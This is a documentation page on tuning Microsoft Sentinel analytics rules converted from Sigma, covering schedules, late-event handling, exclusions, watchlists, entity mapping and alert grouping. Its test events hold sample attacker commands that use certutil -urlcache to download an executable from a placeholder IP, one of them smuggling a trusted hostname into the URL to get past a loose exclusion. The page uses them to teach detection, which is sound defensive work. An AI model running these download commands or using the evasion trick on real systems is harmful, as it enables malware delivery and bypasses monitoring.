---
icon: filter
title: Sentinel tuning
description: Schedule, tune and suppress Sentinel analytics rules without losing events.
badges: ["kusto", "analytics rules", "watchlists"]
---

A converted Sigma rule gives you the KQL for a Sentinel analytics rule, but not the rest of it. The rule also needs a schedule, a lookback window, entity mappings, alert grouping and somewhere to keep its exceptions. Each of those settings can hide events or flood the queue, and none of them is in the Sigma file.

This page covers those settings in the order you meet them. It starts with the schedule, because a bad schedule loses events before any tuning starts. [Sentinel vs Defender](/docs/sentinel) explains which [pipeline](/docs/pipelines) to convert with.

## Frequency and period

A scheduled analytics rule has two time settings. The query frequency says how often the rule runs, from every 5 minutes to every 14 days. The lookup period says how much data each run reads, up to 14 days. Sentinel applies the period as the query's time range, so the converted Sigma query needs no time filter of its own.

The period must be at least as long as the frequency. A rule that runs every hour but reads only the last 30 minutes never looks at the other half of each hour. Microsoft's [ingestion delay guide](https://learn.microsoft.com/en-us/azure/sentinel/ingestion-delay) warns that such a rule leaves gaps in coverage, and Sentinel shows no error for them.

Equal values are the usual choice, and they still miss [late events](/docs/splunk/late-events). Sentinel runs each scheduled rule five minutes after its scheduled time to allow for ingestion. An event that arrives later than that falls behind the window that covered its `TimeGenerated`, and no later run reads that time again.

| Frequency | Period | Result |
|---|---|---|
| 1 hour | 30 minutes | Half of every hour is never searched |
| 1 hour | 1 hour | Complete, unless events arrive late |
| 1 hour | 2 hours | Late events are caught, but most events alert twice |
| 1 day | 8 days | A baseline rule that compares today with the week before |

The last row is a real pattern. Microsoft's [Excessive Windows Logon Failures](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Windows%20Security%20Events/Analytic%20Rules/ExcessiveLogonFailures.yaml) template runs daily over 8 days. It counts today's failures per account and compares them with the previous seven days, so the threshold moves with each account's normal behaviour.

## Late events

The fix for late events is to read a wider window but only alert on rows that arrived since the last run. KQL's `ingestion_time()` returns when a row reached the workspace, which is the time that matters for coverage. The query below follows Microsoft's pattern for a rule that runs every 5 minutes with a 15-minute period.

```kusto [Hand-written: ingestion-time window]
let ingestion_delay = 10m;
let rule_look_back = 5m;
SecurityEvent
| where TimeGenerated >= ago(ingestion_delay + rule_look_back)
| where ingestion_time() > ago(rule_look_back)
| where EventID == 4625 and LogonType == 3
```

The first filter reaches back far enough to hold a late event. The second keeps only rows that arrived in the last five minutes, so each row alerts once even though the windows overlap. Pick `ingestion_delay` from measured data, not a guess.

```kusto [Hand-written: measure ingestion delay]
SecurityEvent
| where TimeGenerated > ago(1d)
| extend delay = ingestion_time() - TimeGenerated
| summarize p95 = percentile(delay, 95), worst = max(delay) by Computer
| order by p95 desc
```

Near-real-time rules are the other answer. An [NRT rule](https://learn.microsoft.com/en-us/azure/sentinel/near-real-time-rules) runs every minute over the rows ingested in the previous minute, so it keys on arrival rather than event time. Microsoft limits a workspace to 50 enabled NRT rules, and they only work on sources whose ingestion delay is under 12 hours. Save them for the few rules where minutes matter, such as a cleared Security log.

> [!WARNING] Overlap without dedup doubles alerts
> Widening the period without the `ingestion_time()` filter catches late events, but it also re-reads events that earlier runs already alerted on. Analysts see each hit two or three times and learn to ignore the rule.

## Hunting before you schedule

Run the converted query by hand before you turn it into a rule. Hunting over the last 14 or 30 days shows what the rule would have produced, and it shows where the noise comes from. Group the results by host and command line, then read the top rows.

```kusto [Hand-written: profile a converted rule]
SecurityEvent
| where TimeGenerated > ago(14d)
| where NewProcessName endswith "\\certutil.exe" and CommandLine contains "urlcache"
| summarize hits = count(), hosts = dcount(Computer) by ParentProcessName, CommandLine
| order by hits desc
```

A pattern that runs on many hosts with the same parent and command line is usually software. A pattern that runs once on one host is what you want the rule to keep. Each benign pattern you find becomes an exclusion, and the next section is about where that exclusion should live.

## Filters or watchlists

Teams disagree about where exclusions belong. Detection-as-code teams keep them in the rule repository, as [Sigma filters](/docs/pipelines/filters), so every change is reviewed, tested and converted with the rule. SOC teams often prefer [watchlists](https://learn.microsoft.com/en-us/azure/sentinel/watchlists-queries), because analysts can add a host to a list in the portal without waiting for a deployment.

Both camps have a point. I keep structural exclusions in Sigma filters: a build agent that fetches its CRL with certutil does so every day, and that fact belongs next to the rule. I use watchlists for lists that change weekly and that other teams own, such as approved scanners or break-glass accounts. A pipeline can add the watchlist check to every converted query, so the Sigma rule stays clean.

```sigma live targets="kusto@azure_monitor" [Watchlist exclusion]
title: Certutil download from cmd
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  parent:
    ParentImage|endswith: '\cmd.exe'
  condition: img and cli and parent
```
```json events
[
  {"_expect": true, "_note": "download from cmd", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"},
  {"_expect": false, "_note": "cert check", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -verify cert.cer", "ParentImage": "C:\\Windows\\System32\\cmd.exe"}
]
```
```yaml pipeline focus="8"
name: Watchlist allowlist
priority: 100
postprocessing:
  - id: watchlist_allowlist
    type: simple_template
    template: |-
      {query}
      | where Computer !in (_GetWatchlist('CertutilAllowedHosts') | project SearchKey)
```

The watchlist check runs in Sentinel, so the test events here cannot exercise it. Microsoft recommends matching on the `SearchKey` column, because it performs best.

> [!FIELD] Microsoft, 2024
> Midnight Blizzard ran its [password spray](/docs/deeper/spraying) through [residential proxy networks](https://www.microsoft.com/en-us/security/blog/2024/01/25/midnight-blizzard-guidance-for-responders-on-nation-state-attack/), using addresses that legitimate users also use and changing them often. Microsoft said that IP indicators could not detect it. The same churn makes IP allowlists unsafe, because an attacker can arrive from the same addresses your users use.

## Narrow exclusions

An exclusion should describe the benign activity as tightly as the detection describes the attack. A loose one turns into a bypass, and attackers look for them. The filter below was written to silence a build agent that downloads a certificate revocation list from the internal PKI server.

Before reading on, try to fix the filter so that the third event alerts again while the build agent stays quiet. The attacker in the third event added the PKI hostname to its own URL as a query string.

```sigma live targets="kusto@azure_monitor,kusto@microsoft_xdr,kusto@sentinel_asim" [Exercise]
title: Certutil download
id: 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
```
```json events
[
  {"_expect": true, "_note": "attacker download", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"},
  {"_expect": false, "_note": "build agent CRL", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://pki.contoso.com/crl/root.crl root.crl", "ParentImage": "C:\\BuildAgent\\bin\\Agent.Worker.exe"},
  {"_expect": true, "_note": "hostname smuggled", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe?x=pki.contoso.com a.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"}
]
```
```yaml filter focus="8-9"
title: Build agent CRL downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
  selection:
    CommandLine|contains: 'pki.contoso.com'
  condition: not selection
```

The filter matches the hostname anywhere in the command line, so any download that mentions it is excluded. The fix ties the exclusion to the build agent as the parent and to a URL that starts with the PKI server. Both conditions must hold, so the attacker's command from `cmd.exe` alerts again.

```sigma live targets="kusto@azure_monitor,kusto@microsoft_xdr,kusto@sentinel_asim" [Solution]
title: Certutil download
id: 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
```
```json events
[
  {"_expect": true, "_note": "attacker download", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"},
  {"_expect": false, "_note": "build agent CRL", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://pki.contoso.com/crl/root.crl root.crl", "ParentImage": "C:\\BuildAgent\\bin\\Agent.Worker.exe"},
  {"_expect": true, "_note": "hostname smuggled", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe?x=pki.contoso.com a.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"}
]
```
```yaml filter focus="8-10"
title: Build agent CRL downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
  selection:
    ParentImage|endswith: '\Agent.Worker.exe'
    CommandLine|contains: ' http://pki.contoso.com/'
  condition: not selection
```

Switch the target to see the same exclusion in all three dialects. The filter uses `ParentImage` and `CommandLine`, which every Kusto pipeline maps. A filter on `Computer` would be simpler to read, but `microsoft_xdr` and `sentinel_asim` cannot convert that field, as [Sentinel vs Defender](/docs/sentinel#known-limits) shows.

> [!FIELD] Microsoft, 2020
> The SUNBURST backdoor ran inside a [trusted, signed SolarWinds DLL](https://www.microsoft.com/en-us/security/blog/2020/12/18/analyzing-solorigate-the-compromised-dll-file-that-started-a-sophisticated-cyberattack-and-how-microsoft-defender-helps-protect/), and the attackers renamed Windows admin tools to blend in. An exclusion for "anything the monitoring server runs" would have hidden all of it. Exclude what a trusted tool does, not everything the tool does.

## Automation rules

[Automation rules](https://learn.microsoft.com/en-us/azure/sentinel/false-positives) act on incidents after a rule has fired. They can close an incident as a benign positive when its entities match a condition, and they can expire on a set date. Sentinel runs matching automation rules in order of their priority number, lowest first.

That makes them the right tool for temporary noise, such as a penetration test or a maintenance window. Create the rule with an expiry date and a tag that says why it exists. For permanent exceptions they are the wrong tool. The analytics rule still runs and still creates the alert, and the exception lives in the portal, outside the rule's history and tests.

> [!TIP] Tag what automation closes
> Have every suppressing automation rule add a tag, such as `auto-closed: pentest-2026-q4`. A monthly query on that tag shows how much each exception hides, and which ones nobody remembers adding.

## Entities

Entity mapping tells Sentinel which columns hold the host, account, IP address or process in each result row. Incidents, the investigation graph and automation conditions all rely on it. A rule can define up to 10 entity mappings with up to 3 identifiers each, and one alert can carry up to 500 entities, split evenly across the mappings.

Sigma has no entity concept, so a converted query returns whatever columns the table has. Map the columns that exist in the target table. For `SecurityEvent` that means `Computer` for the host and `Account` for the user, as in Microsoft's own templates. For Defender tables, use `DeviceName` and `AccountName`. A pipeline can add a `| project` or `| extend` step if a rule needs derived columns, such as a host name without its domain.

```yaml [Hand-written: entity mappings in a rule template]
entityMappings:
  - entityType: Host
    fieldMappings:
      - identifier: FullName
        columnName: Computer
  - entityType: Account
    fieldMappings:
      - identifier: FullName
        columnName: Account
```

## Alert grouping

Two settings decide how many alerts and incidents a rule creates. Event grouping chooses between one alert per run, which summarises every matching row, and one alert per row. One alert per row is capped at 150 alerts per run. Alert grouping then decides whether related alerts from the same rule share an incident, with up to 150 alerts in one incident.

A converted Sigma rule returns raw events, so one alert per row can bury the queue during a busy hour. I use one alert per run and group alerts into incidents by the mapped host entity. Analysts then see one incident per host with every matching event inside it, and a rule that suddenly fires on many hosts stands out.

## Templates on GitHub

Microsoft publishes its analytics rule templates in the [Azure/Azure-Sentinel](https://github.com/Azure/Azure-Sentinel) repository, under each solution's `Analytic Rules` folder. There are more than 2,000 of them. Each template is a YAML file with the query and the settings this page covers: `queryFrequency`, `queryPeriod`, `triggerOperator`, `triggerThreshold`, `entityMappings` and `kind`, which is `Scheduled` or `NRT`.

They are worth reading for their settings even when you write the logic in Sigma. The [NRT Security Event log cleared](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Windows%20Security%20Events/Analytic%20Rules/NRT_SecurityEventLogCleared.yaml) template shows how little an NRT rule needs. The ASIM templates under [Detections/ASimProcess](https://github.com/Azure/Azure-Sentinel/tree/master/Detections/ASimProcess) show the same ideas written against the normalised schema.

## References

- [Microsoft Learn: Handle ingestion delay in scheduled analytics rules](https://learn.microsoft.com/en-us/azure/sentinel/ingestion-delay)
- [Microsoft Learn: Scheduled analytics rules](https://learn.microsoft.com/en-us/azure/sentinel/scheduled-rules-overview)
- [Microsoft Learn: Near-real-time rules](https://learn.microsoft.com/en-us/azure/sentinel/near-real-time-rules)
- [Microsoft Learn: Service limits for Microsoft Sentinel](https://learn.microsoft.com/en-us/azure/sentinel/sentinel-service-limits)
- [Microsoft Learn: Build queries with watchlists](https://learn.microsoft.com/en-us/azure/sentinel/watchlists-queries)
- [Microsoft Learn: Handle false positives](https://learn.microsoft.com/en-us/azure/sentinel/false-positives)
- [Microsoft Learn: Map data fields to entities](https://learn.microsoft.com/en-us/azure/sentinel/map-data-fields-to-entities)
- [Azure-Sentinel repository](https://github.com/Azure/Azure-Sentinel)
- [Azure-Sentinel: Excessive Windows Logon Failures template](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Windows%20Security%20Events/Analytic%20Rules/ExcessiveLogonFailures.yaml)
- [pySigma Kusto backend](https://github.com/AttackIQ/pySigma-backend-kusto)
- [Microsoft: Midnight Blizzard guidance for responders](https://www.microsoft.com/en-us/security/blog/2024/01/25/midnight-blizzard-guidance-for-responders-on-nation-state-attack/)
- [Microsoft: Analyzing Solorigate](https://www.microsoft.com/en-us/security/blog/2020/12/18/analyzing-solorigate-the-compromised-dll-file-that-started-a-sophisticated-cyberattack-and-how-microsoft-defender-helps-protect/)
